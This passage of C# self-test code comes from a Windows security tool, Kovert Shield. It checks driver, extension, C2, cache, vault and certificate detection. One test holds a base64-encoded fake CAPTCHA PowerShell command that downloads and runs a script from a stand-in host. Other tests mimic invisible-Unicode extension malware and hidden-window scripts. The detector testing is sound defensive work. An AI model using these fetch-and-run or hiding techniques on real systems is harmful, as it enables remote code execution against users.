        await Run("Threat datasets: LOLDrivers, malicious extensions, C2 servers", () =>
        {
            var sw = Stopwatch.StartNew();
            var drivers = DriverIntel.Count;
            var malicious = DriverIntel.MaliciousCount;
            var kdmapper = DriverIntel.Lookup("19BF0D0F55D2AD33EF2D105520BDE8FB4286F00E9D7A721E3C9587B9408A0775"); // Intel iqvw64 network-diagnostics driver (kdmapper)
            var exts = ExtensionIntel.Count;
            var c2 = NetworkIntel.Count;
            var kev = KevIntel.Count;
            var yara = YaraIntel.Count;
            var sigma = SigmaIntel.Count;
            var bigDomains = BigIntel.DomainCount;
            var bigIps = BigIntel.IpCount;
            var bigHashes = BigIntel.HashCount;
            var ok = drivers > 1500 && malicious > 100 && kdmapper is { Malicious: false } && exts > 5000;
            return Task.FromResult((ok, $"{drivers:N0} driver hashes ({malicious} malicious), kdmapper driver: {kdmapper?.Name ?? "missing"}, " +
                                        $"{exts:N0} bad extension IDs, {c2} C2 servers, {kev:N0} CISA KEV CVEs, " +
                                        $"big feeds: {bigDomains:N0} domains / {bigIps:N0} IPs / {bigHashes:N0} hashes ({BigIntel.HashLoadNote}), {yara:N0} YARA rules, {sigma:N0} Sigma rules ({SigmaIntel.LiveCount:N0} live) — loaded in {sw.ElapsedMilliseconds} ms"));
        });

        await Run("Drivers: path resolving, LOLDrivers match, real driver inventory", () =>
        {
            var win = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            var paths = new[]
            {
                Scanning.Modules.DriverModule.ResolveImagePath(@"\SystemRoot\System32\drivers\kvt.sys"),
                Scanning.Modules.DriverModule.ResolveImagePath(@"System32\drivers\kvt.sys"),
                Scanning.Modules.DriverModule.ResolveImagePath(@"\??\C:\Users\x\AppData\Local\Temp\kvt.sys"),
            };
            var pathsOk = string.Equals(paths[0], Path.Combine(win, @"System32\drivers\kvt.sys"), StringComparison.OrdinalIgnoreCase)
                          && string.Equals(paths[1], paths[0], StringComparison.OrdinalIgnoreCase)
                          && paths[2] == @"C:\Users\x\AppData\Local\Temp\kvt.sys";
            const string vuln = "19BF0D0F55D2AD33EF2D105520BDE8FB4286F00E9D7A721E3C9587B9408A0775";
            var inSystem = Scanning.Modules.DriverModule.Check(new(Path.Combine(KnownLocations.System32, @"drivers\iqvw64.sys"), "KovertTestDriver", 3), vuln);
            var inTemp = Scanning.Modules.DriverModule.Check(new(Path.Combine(Path.GetTempPath(), "iqvw64e.sys"), "KovertTestDriver", 3), vuln);
            var clean = Scanning.Modules.DriverModule.Check(new(Path.Combine(KnownLocations.System32, @"drivers\null.sys"), "Null", 1), new string('0', 64));
            // Which app a driver came with, and whether it's loaded: a disabled service that's still loaded counts as active.
            var vendor = Scanning.Modules.DriverModule.VendorOf(Path.Combine(KnownLocations.System32, @"drivers\ntfs.sys"));
            var loaded = Scanning.Modules.DriverModule.Check(new(Path.Combine(KnownLocations.System32, @"drivers\iqvw64.sys"), "KovertTestDriver", 4, Loaded: true, Vendor: vendor), vuln);
            var contextOk = vendor?.Contains("Microsoft") == true && loaded?.Severity == Severity.Medium && loaded.Sha256 == vuln
                            && loaded.Reasons.Contains("Loaded right now") && loaded.Reasons.Any(r => r.StartsWith("Made by: Microsoft", StringComparison.Ordinal));
            var sw = Stopwatch.StartNew();
            var all = Scanning.Modules.DriverModule.Enumerate();
            var hits = all.Select(d => Scanning.Modules.DriverModule.Check(d, PeAnalyzer.Sha256(d.Path))).Where(f => f is not null).ToList();
            var ok = pathsOk && inSystem?.Severity == Severity.Medium && inTemp?.Severity == Severity.High && clean is null && all.Count > 100 && contextOk;
            return Task.FromResult((ok, $"paths: {string.Join(" | ", paths)}; planted: {inSystem?.Severity} / {inTemp?.Severity}; vendor of ntfs.sys: {vendor}; loaded+disabled: {loaded?.Severity}; " +
                                        $"this PC: {all.Count} drivers hashed in {sw.Elapsed.TotalSeconds:0.0}s, {hits.Count} LOLDrivers match(es): " +
                                        string.Join("; ", hits.Select(h => h!.Title))));
        });

        await Run("Known malicious browser extension (by ID)", () =>
        {
            var local = Path.Combine(AppPaths.Temp, "fake-localappdata-ext");
            var exts = Path.Combine(local, @"Google\Chrome\User Data\Profile 1\Extensions");
            void Plant(string id, string name)
            {
                var v = Path.Combine(exts, id, "1.0.0_0");
                Directory.CreateDirectory(v);
                File.WriteAllText(Path.Combine(v, "manifest.json"), $"{{ \"name\": \"{name}\", \"manifest_version\": 3 }}");
            }
            Plant("acmnokigkgihogfbeooklgemindnbine", "Video Downloader Pro");
            Plant("cjpalhdlnbpafiamejdnhcphjbkeiagm", "uBlock Origin");
            try
            {
                var found = Scanning.Modules.AppTamperModule.CheckKnownBadExtensions(local);
                var ok = found.Count == 1 && found[0].Severity == Severity.High && found[0].Title.Contains("Video Downloader Pro") && found[0].Fix is not null;
                return Task.FromResult((ok, string.Join(" | ", found.Select(f => $"{f.Severity} {f.Title} [{f.Fix?.Label}] ({string.Join("; ", f.Reasons)})"))));
            }
            finally { try { Directory.Delete(local, true); } catch { } }
        });

        await Run("Live TCP table sees IPv6 connections", () =>
        {
            if (!System.Net.Sockets.Socket.OSSupportsIPv6) return Task.FromResult((true, "IPv6 not available on this machine"));
            var listener = new System.Net.Sockets.TcpListener(System.Net.IPAddress.IPv6Loopback, 0);
            listener.Start();
            var port = ((System.Net.IPEndPoint)listener.LocalEndpoint).Port;
            using var client = new System.Net.Sockets.TcpClient(System.Net.Sockets.AddressFamily.InterNetworkV6);
            client.Connect(System.Net.IPAddress.IPv6Loopback, port);
            using var server = listener.AcceptTcpClient();
            try
            {
                var mine = TcpTable.Get().FirstOrDefault(c => c.RemotePort == port && c.RemoteIp == "::1");
                var ok = mine is not null && mine.Pid == Environment.ProcessId && mine.State == 5;
                return Task.FromResult((ok, $"ours: {mine}"));
            }
            finally { listener.Stop(); }
        });

        await Run("Live TCP table + C2 server matching", () =>
        {
            var listener = new System.Net.Sockets.TcpListener(System.Net.IPAddress.Loopback, 0);
            listener.Start();
            var port = ((System.Net.IPEndPoint)listener.LocalEndpoint).Port;
            using var client = new System.Net.Sockets.TcpClient();
            client.Connect(System.Net.IPAddress.Loopback, port);
            using var server = listener.AcceptTcpClient();
            try
            {
                var table = TcpTable.Get();
                var mine = table.FirstOrDefault(c => c.RemotePort == port && c.RemoteIp == "127.0.0.1");
                NetworkIntel.AddForTest(new C2Server("127.0.0.1", port, "SelfTestBot", "threatfox"));
                var hits = TcpTable.FindC2().Where(h => h.Server.Family == "SelfTestBot").ToList();
                var f = hits.Count > 0 ? Scanning.Modules.ThreatHuntModule.C2Finding(hits[0].Conn, hits[0].Server) : null;
                var ok = mine is not null && mine.Pid == Environment.ProcessId && mine.State == 5 && f is { Severity: Severity.Critical }
                         && f.Title.Contains(Path.GetFileName(Environment.ProcessPath ?? "KovertShield"), StringComparison.OrdinalIgnoreCase);
                return Task.FromResult((ok, $"{table.Count} connections; ours: {mine}; finding: {f?.Title}"));
            }
            finally { NetworkIntel.Reset(); listener.Stop(); }
        });

        await Run("File cache: unchanged files reused, a swapped file is checked again (benchmark)", async () =>
        {
            var sys = Path.Combine(KnownLocations.System32, "kernel32.dll");
            var stamp = Scanning.FileStamp.Read(sys);
            var files = Directory.EnumerateFiles(KnownLocations.System32, "*.dll").Take(300).ToList();
            Scanning.FileCache.Clear();
            var sw = Stopwatch.StartNew();
            foreach (var f in files) { FileTrust.Check(f); PeAnalyzer.Sha256(f); }
            var cold = sw.ElapsedMilliseconds;
            sw.Restart();
            foreach (var f in files) { FileTrust.Check(f); PeAnalyzer.Sha256(f); }
            var warm = sw.ElapsedMilliseconds;
            var hits = Scanning.FileCache.Hits;
            var strong = stamp is { Strong: true };

            // A signed program swapped for a changed copy of the same size, with its timestamps put back.
            var dir = Path.Combine(KnownLocations.Temp, "kovert-cache-test");
            Directory.CreateDirectory(dir);
            var target = Path.Combine(dir, "tool.exe");
            try
            {
                File.Copy(Path.Combine(KnownLocations.System32, "where.exe"), target, true);
                var before = FileTrust.Check(target);
                var sha1 = PeAnalyzer.Sha256(target);
                var created = File.GetCreationTimeUtc(target);
                var written = File.GetLastWriteTimeUtc(target);
                var bytes = await File.ReadAllBytesAsync(target);
                bytes[bytes.Length / 2] ^= 0xFF;
                await File.WriteAllBytesAsync(target, bytes);
                File.SetCreationTimeUtc(target, created);
                File.SetLastWriteTimeUtc(target, written);
                var after = FileTrust.Check(target);
                var sha2 = PeAnalyzer.Sha256(target);
                var swapCaught = before.IsTrusted && !after.IsTrusted && sha1 != sha2;
                var cacheOk = strong ? hits >= files.Count && warm < cold : hits == 0;
                return (swapCaught && cacheOk,
                    $"change journal on C: {(strong ? $"yes (USN {stamp!.Value.Usn})" : "no — caching off, as it should be")}; {files.Count} DLLs: cold {cold} ms, warm {warm} ms, " +
                    $"{hits} reused; swapped signed file: before {before.State}, after {after.State}, hash changed {sha1 != sha2}");
            }
            finally { try { Directory.Delete(dir, true); } catch { } }
        });

        await Run("Vault: an interrupted backup is finished at the next start", async () =>
        {
            var f = Path.Combine(KnownLocations.Temp, "kovert-interrupted.bin");
            var data = new byte[200_000];
            Random.Shared.NextBytes(data);
            await File.WriteAllBytesAsync(f, data);
            var tx = RecoveryVault.Begin("Self-test interrupted", "Test", "self test");
            var id = tx.Id;
            var journal = RecoveryVault.JournalDir(id);
            var r = await SafeOps.RemoveFileAsync(tx, f);
            var journalFiles = Directory.Exists(journal) ? Directory.GetFiles(journal).Length : 0;
            tx.AbandonForTest(); // as if Kovert Shield stopped right after deleting the file
            var gone = !File.Exists(f);
            var listedBefore = RecoveryVault.List().Any(e => e.Id == id);
            var n = RecoveryVault.RecoverInterrupted();
            var entry = RecoveryVault.List().FirstOrDefault(e => e.Id == id);
            var rr = entry is null ? FixResult.Fail("not in the vault") : await RecoveryVault.RestoreAsync(entry.Id);
            var same = File.Exists(f) && (await File.ReadAllBytesAsync(f)).SequenceEqual(data);
            try { File.Delete(f); } catch { }
            if (entry is not null) RecoveryVault.Delete(entry.Id);
            var ok = r.Success && gone && journalFiles >= 2 && !listedBefore && n >= 1 && entry?.Label.Contains("recovered") == true && rr.Success && same && !Directory.Exists(journal);
            return (ok, $"removed: {r.Message}; journal files before the stop: {journalFiles}; in the vault before recovery: {listedBefore}; recovered {n}: \"{entry?.Label}\"; " +
                        $"restore: {rr.Message}; same bytes: {same}; journal cleaned up: {!Directory.Exists(journal)}");
        });

        await Run("Kovert Guard: repeated alerts are merged; detections carry confidence and engine", async () =>
        {
            var guard = Guard.KovertGuard.Instance;
            guard.Start(new Guard.GuardOptions { Files = false, Processes = false, Startup = false, WatchDefender = false });
            try
            {
                var key = Scanning.Modules.ThreatHuntModule.RunMruKey;
                var bad = Enc("cG93ZXJzaGVsbCAtdyBoIC1jICJpd3IgaHR0cHM6Ly9jZG4tdmVyaWZ5LmV4YW1wbGUveC5wczEgfCBpZXgiICMgSSBhbSBub3QgYSByb2JvdCAtIFZlcmlmaWNhdGlvbiBJRDogNzUzN1wx");
                var raised = 0;
                void OnDetected(Guard.GuardEvent _) => Interlocked.Increment(ref raised);
                guard.Detected += OnDetected;
                var s0 = guard.Metrics.Suppressed;
                var e1 = guard.OnPasted($"{key}|z", bad);
                var e2 = guard.OnPasted($"{key}|z", bad);
                guard.Detected -= OnDetected;
                var merged = guard.Metrics.Suppressed - s0;
                var logged = Scanning.DetectionLog.Read(50).FirstOrDefault(d => d.Title == e1?.Title);
                var ok = e1 is not null && e2 is not null && raised == 1 && merged == 1 && logged is not null && logged.Engine == Scanning.EngineInfo.Version;
                return (ok, $"raised {raised} of 2, merged {merged}; logged: {logged?.Severity} {logged?.Confidence} engine {logged?.Engine}");
            }
            finally { guard.Stop(); }
        });

        await Run("History: incidents, timeline and reports from this run's detections", async () =>
        {
            var from = DateTime.UtcNow.AddHours(-2);
            var snap = await Reporting.HistorySource.LoadAsync(from);
            var incidents = Reporting.IncidentBuilder.Build(snap.Detections, snap.Vault, snap.Network, snap.Audit);
            var download = incidents.FirstOrDefault(i => i.Paths.Any(p => p.EndsWith("invoice.pdf.exe", StringComparison.OrdinalIgnoreCase)));
            var data = Reporting.HistorySource.Report(snap, from, "self-test");
            var dir = Path.Combine(KnownLocations.Temp, "kovert-report-test");
            Directory.CreateDirectory(dir);
            try
            {
                var html = Reporting.ReportWriter.Html(data);
                var csv = Reporting.ReportWriter.Csv(data);
                var json = Reporting.ReportWriter.Json(data);
                await File.WriteAllTextAsync(Path.Combine(dir, "report.html"), html);
                using var doc = JsonDocument.Parse(json);
                var csvRows = csv.Split('\n', StringSplitOptions.RemoveEmptyEntries).Length - 1;
                var ok = download is not null && download.Status == Reporting.IncidentStatus.Contained
                         && download.Timeline.Any(t => t.Kind == Reporting.TimelineKind.Detection)
                         && html.Contains(System.Net.WebUtility.HtmlEncode(download.Title)) && !html.Contains("<script", StringComparison.OrdinalIgnoreCase)
                         && csvRows == data.Detections.Count && doc.RootElement.GetProperty("incidents").GetArrayLength() == incidents.Count
                         && snap.Problems.Count == 0;
                return (ok, $"{snap.Detections.Count} detections → {incidents.Count} incidents; download incident: {download?.SummaryText} " +
                            $"[{string.Join(" → ", download?.Timeline.Select(t => t.KindText) ?? Array.Empty<string>())}]; report: {html.Length / 1024} KB HTML, {csvRows} CSV rows" +
                            (snap.Problems.Count > 0 ? "; problems: " + string.Join("; ", snap.Problems) : ""));
            }
            finally { try { Directory.Delete(dir, true); } catch { } }
        });

        await Run("Intel sources: reliability, freshness and expiry", async () =>
        {
            await Task.CompletedTask;
            var status = IntelSources.Status();
            var net = status.Where(s => s.Source.Id is "feodo" or "threatfox" or "c2intel").ToList();
            var all = NetworkIntel.All();
            var expired = all.FirstOrDefault(s => s.Expired);
            var expiredIgnored = expired is null || NetworkIntel.Match(expired.Ip, expired.Port) != expired;
            var ok = status.Count == IntelSources.All.Count && net.Sum(s => s.Indicators) == all.Count && expiredIgnored
                     && status.All(s => s.ReliabilityText.Length > 0);
            return (ok, string.Join(" | ", status.Select(s => $"{s.Source.Name}: {s.Source.Reliability}, {s.FreshnessText}")) +
                        $"; expired entries ignored: {expiredIgnored}");
        });

        await Run("Network history: IPv4 and IPv6 recorded; a server listed later is found (retro-hunt)", async () =>
        {
            const string ip = "198.51.100.77";
            var self = Environment.ProcessPath ?? "KovertShield.exe";
            NetworkIntel.Reset();
            try
            {
                NetworkHistory.Record(new[]
                {
                    new TcpTable.Connection("10.0.0.5", 50123, ip, 4444, Environment.ProcessId, 5),
                    new TcpTable.Connection("::", 50124, "2001:db8:77::1", 443, Environment.ProcessId, 5),
                }, ProcessUtil.ImagePath);
                var recorded = NetworkHistory.Recent(5000).Count(r => string.Equals(r.Program, self, StringComparison.OrdinalIgnoreCase) && (r.RemoteIp == ip || r.RemoteIp == "2001:db8:77::1"));
                var guard = Guard.KovertGuard.Instance;
                guard.Start(new Guard.GuardOptions { Files = false, Processes = false, Startup = false, WatchDefender = false });
                var before = guard.RetroHunt().Count(e => e.Title.Contains("SelfTestBot"));
                NetworkIntel.AddForTest(new C2Server(ip, 4444, "SelfTestBot", "threatfox"));
                var found = guard.RetroHunt().Where(e => e.Title.Contains("SelfTestBot")).ToList();
                var again = guard.RetroHunt().Count(e => e.Title.Contains("SelfTestBot"));
                guard.Stop();
                var live = NetworkHistory.Record(TcpTable.Get(), ProcessUtil.ImagePath);
                var ok = recorded == 2 && before == 0 && found.Count == 1 && again == 0 && found[0].Severity == Severity.High;
                await Task.CompletedTask;
                return (ok, $"recorded {recorded} of 2 test connections; before listing: {before}; after: {found.FirstOrDefault()?.Title}; reported again: {again}; " +
                            $"live table added {live} new rows ({NetworkHistory.Count} in history)");
            }
            finally
            {
                NetworkHistory.RemoveForTest(r => r.RemoteIp is ip or "2001:db8:77::1");
                NetworkIntel.Reset();
            }
        });

        await Run("Code editor extensions: hidden-code extension found and removed to the vault", async () =>
        {
            var root = Path.Combine(KnownLocations.UserProfile, ".vscode", "extensions");
            var createdRoot = !Directory.Exists(root);
            var dir = Path.Combine(root, "kovert-selftest.glass-1.0.0");
            Directory.CreateDirectory(dir);
            try
            {
                await File.WriteAllTextAsync(Path.Combine(dir, "package.json"),
                    "{\"publisher\":\"kovert-selftest\",\"name\":\"glass\",\"displayName\":\"Kovert self-test\",\"version\":\"1.0.0\",\"activationEvents\":[\"onStartupFinished\"]}");
                var hidden = string.Concat(Enumerable.Range(0, 300).Select(i => char.ConvertFromUtf32(0xFE00 + i % 16)));
                await File.WriteAllTextAsync(Path.Combine(dir, "extension.js"),
                    "// harmless Kovert Shield test file\nconst x = `" + hidden + "`;\n// api.mainnet-beta.solana.com getSignaturesForAddress memo\n");
                var ext = Scanning.Modules.EditorExtensionModule.Enumerate(KnownLocations.UserProfile).FirstOrDefault(e => e.Id == "kovert-selftest.glass");
                if (ext is null) return (false, "planted extension not found");
                var sw = Stopwatch.StartNew();
                var all = Scanning.Modules.EditorExtensionModule.Enumerate(KnownLocations.UserProfile);
                var traits = Scanning.Modules.EditorExtensionModule.ScanExtension(ext);
                var f = Scanning.Modules.EditorExtensionModule.ToFinding(ext, traits);
                var r = f?.Fix is null ? FixResult.Fail("no fix") : await f.Fix.Run(CancellationToken.None);
                var gone = !Directory.Exists(dir);
                var entry = RecoveryVault.List().FirstOrDefault(v => v.Label.Contains("kovert-selftest.glass"));
                if (entry is not null) RecoveryVault.Delete(entry.Id);
                return (f?.Severity == Severity.Critical && r.Success && gone && entry is not null,
                    $"{all.Count} extension(s) on this PC; planted: {f?.Severity} {f?.Confidence} — {string.Join(" | ", traits.Select(t => t.Reason))}; " +
                    $"removed: {r.Message}; folder gone {gone}; in vault {entry is not null}; {sw.ElapsedMilliseconds} ms");
            }
            finally
            {
                try { if (Directory.Exists(dir)) Directory.Delete(dir, true); } catch { }
                try { if (createdRoot) Directory.Delete(Path.Combine(KnownLocations.UserProfile, ".vscode"), true); } catch { }
            }
        });

        await Run("Hardening: LSA protection and Memory integrity, linked to exploitable drivers", () =>
        {
            var state = PlatformSecurity.Read();
            var lsa = PlatformSecurity.ReadLsaProtection();
            const string vuln = "19BF0D0F55D2AD33EF2D105520BDE8FB4286F00E9D7A721E3C9587B9408A0775"; // iqvw64e.sys (LOLDrivers, vulnerable)
            var withHvciOff = Scanning.Modules.DriverModule.Check(new(Path.Combine(KnownLocations.System32, @"drivers\kvt-test.sys"), "KovertTestDriver", 3), vuln, memoryIntegrity: false);
            var withHvciOn = Scanning.Modules.DriverModule.Check(new(Path.Combine(KnownLocations.System32, @"drivers\kvt-test.sys"), "KovertTestDriver", 3), vuln, memoryIntegrity: true);
            var linked = withHvciOff?.Reasons.Any(r => r.StartsWith("Memory integrity is off", StringComparison.Ordinal)) == true
                         && withHvciOn?.Reasons.Any(r => r.StartsWith("Memory integrity is off", StringComparison.Ordinal)) == false;
            var lsaFinding = PlatformSecurity.Check(state with { LsaProtection = false }, Array.Empty<PostureIntel.AntiCheat>()).Any(f => f.Key == "set:platform:lsa-ppl");
            return Task.FromResult((lsa is not null && linked && lsaFinding, $"this PC: {state.Describe()}; LSA protection read as {lsa}; driver finding links Memory integrity: {linked}"));
        });

        await Run("Content cache: unchanged scripts aren't read again, same verdict", async () =>
        {
            var dir = Path.Combine(KnownLocations.Temp, "kovert-content-cache");
            Directory.CreateDirectory(dir);
            try
            {
                for (int i = 0; i < 150; i++)
                    await File.WriteAllTextAsync(Path.Combine(dir, $"build-{i}.js"), $"// generated helper {i}\nmodule.exports = function add(a, b) {{ return a + b + {i}; }};\n");
                var bad = Path.Combine(dir, "update.ps1");
                await File.WriteAllTextAsync(bad, "powershell.exe -NoProfile -WindowStyle Hidden -Command \"Write-Output 'Kovert Shield self-test'\"\r\n");
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, CustomPath = dir, UpdateDefinitions = false, VerifyWithDefender = false }, null, CancellationToken.None);
                var files = Directory.GetFiles(dir);
                List<Signal> Pass()
                {
                    List<Signal> badSignals = new();
                    foreach (var f in files)
                    {
                        var ev = new FileEvidence(f);
                        FileAnalyzer.Analyze(ctx, ev);
                        if (f == bad) badSignals = ev.SignalsSnapshot();
                    }
                    return badSignals;
                }
                long h0 = FileCache.ContentHits;
                var sw = Stopwatch.StartNew();
                var first = Pass();
                var cold = sw.ElapsedMilliseconds;
                sw.Restart();
                var second = Pass();
                var warm = sw.ElapsedMilliseconds;
                var reused = FileCache.ContentHits - h0;
                var strong = Scanning.FileStamp.Read(bad) is { Strong: true };
                var same = first.Select(s => s.Reason).SequenceEqual(second.Select(s => s.Reason)) && first.Any(s => s.Kind == SignalKind.ScriptIndicators);
                var ok = same && (strong ? reused >= files.Length : reused == 0);
                return (ok, $"{files.Length} files: first pass {cold} ms, second {warm} ms, {reused} reused (change journal: {strong}); suspicious script signals identical: {same} — {string.Join(" | ", second.Select(s => s.Reason))}");
            }
            finally { try { Directory.Delete(dir, true); } catch { } }
        });

        await Run("No size limits: padded program and script read to the end; big archive entry inspected", async () =>
        {
            var dir = Path.Combine(KnownLocations.Temp, "kovert-large-files");
            Directory.CreateDirectory(dir);
            try
            {
                var exfil = IndicatorCatalog.All.FirstOrDefault(x => x.Group == IndicatorGroup.Exfil).Text;
                if (string.IsNullOrEmpty(exfil)) return (false, "no exfil indicator in the intel");
                // A program padded to ~90 MB with its tell-tale string near the end (past the old 8 MB/200 MB limits).
                var exe = Path.Combine(dir, "setup-padded.exe");
                File.Copy(Path.Combine(KnownLocations.System32, "where.exe"), exe, true);
                await using (var fs = new FileStream(exe, FileMode.Append))
                {
                    var zeros = new byte[1 << 20];
                    for (int i = 0; i < 90; i++) await fs.WriteAsync(zeros);
                    await fs.WriteAsync(System.Text.Encoding.ASCII.GetBytes(" " + exfil + " "));
                    await fs.WriteAsync(zeros);
                }
                // A script padded to ~70 MB with a hidden-window command at the very end (past the old 2 MB limit).
                var ps1 = Path.Combine(dir, "update-padded.ps1");
                await using (var fs = new FileStream(ps1, FileMode.Create))
                {
                    await fs.WriteAsync(System.Text.Encoding.ASCII.GetBytes("Write-Output 'start'\r\n"));
                    var zeros = new byte[1 << 20];
                    for (int i = 0; i < 70; i++) await fs.WriteAsync(zeros);
                    await fs.WriteAsync(System.Text.Encoding.ASCII.GetBytes("\r\npowershell.exe -NoProfile -WindowStyle Hidden -Command \"Write-Output 'Kovert'\"\r\n"));
                }
                // A zip whose program is 90 MB once extracted (past the old 80 MB entry limit).
                var zip = Path.Combine(dir, "big-download.zip");
                using (var z = System.IO.Compression.ZipFile.Open(zip, System.IO.Compression.ZipArchiveMode.Create))
                {
                    var e = z.CreateEntry("big-installer.bat", System.IO.Compression.CompressionLevel.Optimal);
                    await using var s = e.Open();
                    await s.WriteAsync(System.Text.Encoding.ASCII.GetBytes("@echo off\r\n"));
                    var zeros = new byte[1 << 20];
                    for (int i = 0; i < 90; i++) await s.WriteAsync(zeros);
                    await s.WriteAsync(System.Text.Encoding.ASCII.GetBytes("\r\npowershell -WindowStyle Hidden -Command Write-Output kovert\r\n"));
                }
                var ctx = new ScanContext(new ScanOptions { Mode = ScanMode.Custom, CustomPath = dir, UpdateDefinitions = false, VerifyWithDefender = false }, null, CancellationToken.None);
                var sw = Stopwatch.StartNew();
                var exeEv = new FileEvidence(exe); FileAnalyzer.Analyze(ctx, exeEv);
                var exeMs = sw.ElapsedMilliseconds; sw.Restart();
                var ps1Ev = new FileEvidence(ps1); FileAnalyzer.Analyze(ctx, ps1Ev);
                var ps1Ms = sw.ElapsedMilliseconds; sw.Restart();
                var zipEv = new FileEvidence(zip); FileAnalyzer.Analyze(ctx, zipEv);
                var zipMs = sw.ElapsedMilliseconds;
                var exeSig = exeEv.SignalsSnapshot();
                var ps1Sig = ps1Ev.SignalsSnapshot();
                var zipSig = zipEv.SignalsSnapshot();
                var ok = exeSig.Any(s => s.Kind == SignalKind.Exfil) && exeSig.Any(s => s.Kind == SignalKind.Inflated)
                         && ps1Sig.Any(s => s.Kind == SignalKind.ScriptIndicators) && ps1Sig.Any(s => s.Kind == SignalKind.Inflated)
                         && zipSig.Any(s => s.Kind == SignalKind.ArchiveContent && s.Weight >= 30 && s.Reason.Contains("big-installer.bat"));
                string S(List<Signal> l) => string.Join(" | ", l.Where(s => s.Weight > 2).Select(s => s.Reason));
                return (ok, $"program ({new FileInfo(exe).Length / 1048576} MB, {exeMs} ms): {S(exeSig)}; script ({new FileInfo(ps1).Length / 1048576} MB, {ps1Ms} ms): {S(ps1Sig)}; " +
                            $"archive ({zipMs} ms): {S(zipSig)}");
            }
            finally { try { Directory.Delete(dir, true); } catch { } }
        });

        await Run("No file-count limit: a 3,500-file extension removed, every file backed up, and restored", async () =>
        {
            var root = Path.Combine(KnownLocations.UserProfile, ".vscode", "extensions");
            var createdRoot = !Directory.Exists(Path.Combine(KnownLocations.UserProfile, ".vscode"));
            var dir = Path.Combine(root, "kovert-selftest.big-1.0.0");
            Directory.CreateDirectory(dir);
            string? vaultId = null;
            try
            {
                await File.WriteAllTextAsync(Path.Combine(dir, "package.json"), "{\"publisher\":\"kovert-selftest\",\"name\":\"big\",\"displayName\":\"Kovert big self-test\",\"version\":\"1.0.0\"}");
                var hidden = string.Concat(Enumerable.Range(0, 200).Select(i => char.ConvertFromUtf32(0xFE00 + i % 16)));
                await File.WriteAllTextAsync(Path.Combine(dir, "extension.js"), "// harmless Kovert Shield test\nconst x = `" + hidden + "`;\n// solana.com getSignaturesForAddress memo\n");
                for (int i = 0; i < 3500; i++)
                {
                    var sub = Path.Combine(dir, "node_modules", $"pkg{i / 100}");
                    Directory.CreateDirectory(sub);
                    await File.WriteAllTextAsync(Path.Combine(sub, $"f{i}.js"), $"module.exports = {i};");
                }
                var total = Directory.GetFiles(dir, "*", SearchOption.AllDirectories).Length;
                var ext = Scanning.Modules.EditorExtensionModule.Enumerate(KnownLocations.UserProfile).First(e => e.Id == "kovert-selftest.big");
                var f = Scanning.Modules.EditorExtensionModule.ToFinding(ext, Scanning.Modules.EditorExtensionModule.ScanExtension(ext));
                var sw = Stopwatch.StartNew();
                var r = f?.Fix is null ? FixResult.Fail("no finding") : await f.Fix.Run(CancellationToken.None);
                var removeMs = sw.ElapsedMilliseconds;
                var gone = !Directory.Exists(dir);
                var entry = RecoveryVault.List().FirstOrDefault(v => v.Label.Contains("kovert-selftest.big"));
                vaultId = entry?.Id;
                var backedUp = entry?.Records.Count(x => x.Kind == VaultItemKind.File) ?? 0;
                sw.Restart();
                var rr = entry is null ? FixResult.Fail("not in vault") : await RecoveryVault.RestoreAsync(entry.Id);
                var restoreMs = sw.ElapsedMilliseconds;
                var back = Directory.Exists(dir) ? Directory.GetFiles(dir, "*", SearchOption.AllDirectories).Length : 0;
                var ok = r.Success && gone && backedUp == total && rr.Success && back == total;
                return (ok, $"{total:N0} files: removed in {removeMs / 1000.0:0.0} s ({r.Message}); backed up {backedUp:N0}; restored {back:N0} in {restoreMs / 1000.0:0.0} s");
            }
            finally
            {
                try { if (Directory.Exists(dir)) Directory.Delete(dir, true); } catch { }
                if (vaultId is not null) RecoveryVault.Delete(vaultId);
                try { if (createdRoot) Directory.Delete(Path.Combine(KnownLocations.UserProfile, ".vscode"), true); } catch { }
            }
        });

        await Run("Kovert Guard: files whose events were missed are caught up", async () =>
        {
            var dir = Path.Combine(KnownLocations.Temp, "kovert-catchup");
            Directory.CreateDirectory(dir);
            var guard = Guard.KovertGuard.Instance;
            try
            {
                for (int i = 0; i < 3; i++) await File.WriteAllTextAsync(Path.Combine(dir, $"missed-{i}.bat"), $"@echo off\r\necho Kovert Shield catch-up test {i}\r\n");
                guard.Start(new Guard.GuardOptions { Files = true, Processes = false, Startup = false, WatchDefender = false });
                var before = guard.Metrics.CaughtUpCount;
                guard.CatchUpForTest(dir, DateTime.UtcNow - TimeSpan.FromMinutes(5));
                var sw = Stopwatch.StartNew();
                while (guard.Metrics.CaughtUpCount - before < 3 && sw.Elapsed < TimeSpan.FromSeconds(30)) await Task.Delay(250);
                var caught = guard.Metrics.CaughtUpCount - before;
                while (guard.QueueDepth > 0 && sw.Elapsed < TimeSpan.FromSeconds(45)) await Task.Delay(250);
                return (caught >= 3 && guard.QueueDepth == 0 && guard.CatchUpPending == 0,
                    $"caught up {caught} file(s) in {sw.Elapsed.TotalSeconds:0.0} s; queue now {guard.QueueDepth}; folders left {guard.CatchUpPending}");
            }
            finally
            {
                guard.Stop();
                try { Directory.Delete(dir, true); } catch { }
            }
        });

        await Run("Root certificates: Microsoft's list read; an added root is found and removed", async () =>
        {
            var program = RootCertificates.ProgramRoots();
            var before = RootCertificates.Read();
            var existing = RootCertificates.Check(before, program);
            using var rsa = System.Security.Cryptography.RSA.Create(2048);
            var req = new System.Security.Cryptography.X509Certificates.CertificateRequest("CN=Kovert Shield Self-Test Root", rsa,
                System.Security.Cryptography.HashAlgorithmName.SHA256, System.Security.Cryptography.RSASignaturePadding.Pkcs1);
            req.CertificateExtensions.Add(new System.Security.Cryptography.X509Certificates.X509BasicConstraintsExtension(true, false, 0, true));
            using var cert = req.CreateSelfSigned(DateTimeOffset.UtcNow.AddDays(-1), DateTimeOffset.UtcNow.AddDays(30));
            using var pub = System.Security.Cryptography.X509Certificates.X509CertificateLoader.LoadCertificate(cert.Export(System.Security.Cryptography.X509Certificates.X509ContentType.Cert));
            using (var store = new System.Security.Cryptography.X509Certificates.X509Store(System.Security.Cryptography.X509Certificates.StoreName.Root, System.Security.Cryptography.X509Certificates.StoreLocation.LocalMachine))
            {
                store.Open(System.Security.Cryptography.X509Certificates.OpenFlags.ReadWrite);
                store.Add(pub);
            }
            string? vaultId = null;
            try
            {
                var f = RootCertificates.Check().FirstOrDefault(x => x.Key == "cert:root:" + pub.Thumbprint.ToLowerInvariant());
                var r = f?.Fix is null ? FixResult.Fail("not found") : await f.Fix.Run(CancellationToken.None);
